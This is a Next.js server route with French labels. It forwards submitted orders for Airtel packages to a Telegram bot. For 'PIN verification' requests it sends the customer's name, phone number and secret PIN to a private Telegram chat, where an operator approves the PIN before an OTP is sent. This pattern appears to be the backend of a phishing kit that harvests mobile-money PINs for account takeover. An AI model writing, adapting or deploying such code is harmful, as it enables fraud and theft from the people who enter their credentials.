import { NextResponse } from 'next/server';

export async function POST(req: Request) {
  const body = await req.json();
  const token = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;

  if (!token || !chatId) {
    console.log('Telegram non configuré:', body);
    return NextResponse.json({ ok: false, error: 'TELEGRAM_BOT_TOKEN au CHAT_ID manquant dans Vercel' });
  }

  let text = '';
  let keyboard = null;

  if (body.type === 'VERIFICATION_PIN') {
    text = `🔐 DEMANDE D'APPROBATION - PIN SECRET\n\n👤 Nom: ${body.nom}\n📱 Airtel: ${body.phone}\n📦 Forfait: ${body.forfait} - ${body.prix}$\n🔑 PIN Secret saisi: ${body.pin}\n\nCe PIN est-il CORRECT ?\n✅ = Envoyer le code OTP au client\n❌ = Refuser`;
    keyboard = {
      inline_keyboard: [[
        { text: '✅ APPROUVER - PIN Correct', callback_data: `approve_${body.phone}` },
        { text: '❌ REFUSER - PIN Faux', callback_data: `reject_${body.phone}` }
      ]]
    };
  } else if (body.type === 'NOUVELLE_COMMANDE') {
    text = `📡 NOUVELLE COMMANDE\n\n👤 ${body.nom}\n📱 ${body.phone}\n📦 ${body.forfait} - ${body.prix}$\n⏳ ${body.validite}`;
  } else if (body.type === 'ACTIVATION_REUSSIE') {
    text = `✅ ACTIVATION: ${body.nom} - ${body.forfait}`;
  }

  try {
    const res = await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: chatId, text, reply_markup: keyboard })
    });
    const data = await res.json();
    console.log('Telegram result:', data);
    return NextResponse.json({ ok: true, telegram: data });
  } catch (e) {
    return NextResponse.json({ ok: false, error: String(e) }, { status: 500 });
  }
}
